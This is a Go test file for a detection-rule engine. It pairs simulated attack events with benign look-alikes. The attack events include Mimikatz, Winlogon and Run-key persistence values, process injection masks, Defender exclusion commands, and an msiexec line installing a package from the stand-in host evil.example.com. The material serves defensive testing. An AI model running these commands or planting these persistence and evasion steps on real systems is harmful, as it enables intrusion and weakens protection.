package rules

import (
	"slices"
	"testing"
	"time"

	"github.com/Ruby570bocadito/bluetardigrade/pkg/model"
)

// The December 2026 detection round: the rules it added and the noisy
// ones it narrowed, each with the attack it must catch and the
// administration it must leave alone.

func access(sourceImage, target, mask string) *model.Event {
	return &model.Event{
		ID: "cov-access", Timestamp: time.Now().UTC(), Type: model.TypeProcessAccess, Source: "sysmon", Host: "LAB-WKS-01",
		Process: &model.Process{PID: 1000, Name: "app.exe", Image: sourceImage},
		Target:  &model.Process{PID: 2000, Name: target},
		Access:  &model.ProcessAccess{GrantedAccess: mask},
	}
}

func ruleNames(e *Engine, ev *model.Event) []string {
	var names []string
	for _, h := range e.Evaluate(ev) {
		names = append(names, h.Rule.Name)
	}
	return names
}

func TestDetectionRoundAttackCases(t *testing.T) {
	e := loadTestEngine(t)
	cases := []struct {
		name string
		ev   *model.Event
		want string
	}{
		{"mimikatz without a command line", proc("mimikatz.exe", `C:\Users\Public\mimikatz.exe`, "", ""),
			"Proceso con nombre de Mimikatz"},
		{"winlogon shell", reg(`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "Shell", `explorer.exe, C:\Users\Public\upd.exe`),
			"Persistencia en Winlogon (Shell o Userinit)"},
		{"winlogon userinit", reg(`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "Userinit", `C:\Windows\system32\userinit.exe,C:\ProgramData\u.exe,`),
			"Persistencia en Winlogon (Shell o Userinit)"},
		{"policy run key", reg(`HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run`, "upd", `C:\Users\Public\upd.exe`),
			"Persistencia en la clave Run de directivas del Explorador"},
		{"injection into explorer", access(`C:\Users\jdoe\AppData\Local\Temp\loader.exe`, "explorer.exe", "0x1fffff"),
			"Inyeccion en un proceso del sistema desde una carpeta de usuario"},
		{"injection with the minimal mask", access(`C:\ProgramData\x\x.exe`, "svchost.exe", "0x002A"),
			"Inyeccion en un proceso del sistema desde una carpeta de usuario"},
		{"add-mppreference path", proc("powershell.exe", "", `powershell.exe -c "Add-MpPreference -ExclusionPath C:\Users\Public"`, ""),
			"Exclusion de Defender anadida con Add-MpPreference"},
		{"set-mppreference process exclusion", proc("powershell.exe", "", `powershell.exe Set-MpPreference -ExclusionProcess upd.exe`, ""),
			"Manipulacion de Windows Defender"},
		{"msiexec from a url", proc("msiexec.exe", "", `msiexec.exe /q /i https://evil.example.com/p.msi`, ""),
			"Instalacion remota con msiexec"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := ruleNames(e, tc.ev); !slices.Contains(got, tc.want) {
				t.Fatalf("expected %q, got %v", tc.want, got)
			}
		})
	}
}

func TestDetectionRoundBenignTwins(t *testing.T) {
	e := loadTestEngine(t)
	cases := []struct {
		name  string
		ev    *model.Event
		quiet string
	}{
		{"default winlogon shell", reg(`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "Shell", "explorer.exe"),
			"Persistencia en Winlogon (Shell o Userinit)"},
		{"default userinit", reg(`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "Userinit", `C:\Windows\system32\userinit.exe,`),
			"Persistencia en Winlogon (Shell o Userinit)"},
		{"other winlogon value", reg(`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`, "AutoRestartShell", "1"),
			"Persistencia en Winlogon (Shell o Userinit)"},
		{"teams opening its own child", access(`C:\Users\jdoe\AppData\Local\Microsoft\Teams\current\Teams.exe`, "Teams.exe", "0x1fffff"),
			"Inyeccion en un proceso del sistema desde una carpeta de usuario"},
		{"task manager reading explorer", access(`C:\Windows\System32\Taskmgr.exe`, "explorer.exe", "0x1fffff"),
			"Inyeccion en un proceso del sistema desde una carpeta de usuario"},
		{"query rights only", access(`C:\Users\jdoe\AppData\Local\Temp\tool.exe`, "explorer.exe", "0x1410"),
			"Inyeccion en un proceso del sistema desde una carpeta de usuario"},
		{"reading defender preferences", proc("powershell.exe", "", `powershell.exe -c "Get-MpPreference | Select ExclusionPath"`, ""),
			"Exclusion de Defender anadida con Add-MpPreference"},
		{"local msi with a url property", proc("msiexec.exe", "", `msiexec.exe /i "C:\Users\jdoe\Downloads\OfficeSetup.msi" /qn INSTALLURL=https://officecdn.microsoft.com/pr`, ""),
			"Instalacion remota con msiexec"},
		{"msi from the software share", proc("msiexec.exe", "", `msiexec.exe /i \\fs01\software\7zip.msi /qn`, ""),
			"Instalacion remota con msiexec"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := ruleNames(e, tc.ev); slices.Contains(got, tc.quiet) {
				t.Fatalf("benign event fired %q (all hits: %v)", tc.quiet, got)
			}
		})
	}
}
